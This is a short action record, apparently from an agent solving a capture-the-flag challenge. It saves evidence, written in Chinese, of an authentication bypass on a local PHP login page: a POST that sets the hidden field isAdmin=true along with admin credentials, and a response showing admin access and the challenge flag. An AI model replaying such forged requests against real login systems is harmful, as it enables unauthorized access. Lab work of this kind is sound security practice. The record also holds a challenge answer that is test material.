# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体 http://127.0.0.1:32850/index.php（PHP 5.6.40/Apache）。动作：POST application/x-www-form-urlencoded，body 为 isAdmin=true\u0026password=homer\u0026username=admin。观测：HTTP 200，响应含 \"Welcome Admin\" 与 \"flag{1d0287b6-9de1-4c01-9d39-40aeed9d310d}\"。控制含义：登录依赖客户端可控隐藏字段 isAdmin，提交 isAdmin=true 即绕过认证——典型业务逻辑/权限绕过，flag 已获取。","evidence_id":"auth01-isadmin-bypass","identifier":"save_flag_evidence"}
```

